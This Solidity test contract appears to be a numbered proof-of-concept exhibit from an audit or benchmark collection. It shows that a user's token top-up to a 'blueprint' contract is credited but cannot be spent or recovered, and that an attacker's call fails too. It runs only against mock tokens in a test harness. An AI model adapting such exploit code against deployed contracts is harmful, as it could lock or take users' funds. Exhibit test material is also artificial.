// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_511_L03_r1 is ExhibitHarness {
    address internal alice = vm.addr(0xA11CE);
    address internal bob = vm.addr(0xB0B);
    uint256 internal constant AMOUNT = 100e18;

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), AMOUNT);
    }

    function _aliceTopUp() private {
        mockToken.mint(alice, AMOUNT);

        vm.prank(alice);
        mockToken.approve(address(blueprint), AMOUNT);

        vm.prank(alice);
        blueprint.userTopUp(address(mockToken), AMOUNT);
    }

    function _tryCreateAgent(address user, bytes32 pid) private returns (bool ok) {
        vm.prank(user);
        (ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                pid,
                "proposal",
                address(0),
                "https://example.com",
                address(mockToken)
            )
        );
    }

    function exploit() internal override {
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        _configurePayment();
        _aliceTopUp();

        assertEq(blueprint.userTopUpMp(alice, address(mockToken)), AMOUNT, "top-up not credited");
        assertEq(mockToken.balanceOf(alice), 0, "alice still has tokens");

        bool aliceOk = _tryCreateAgent(alice, bytes32(uint256(1)));
        assertFalse(aliceOk, "alice spent her top-up credit");

        bool bobOk = _tryCreateAgent(bob, bytes32(uint256(2)));
        assertFalse(bobOk, "bob consumed alice's top-up credit");

        assertEq(blueprint.userTopUpMp(alice, address(mockToken)), AMOUNT, "credit was consumed");
        assertEq(mockToken.balanceOf(alice), 0, "alice recovered tokens");
    }
}
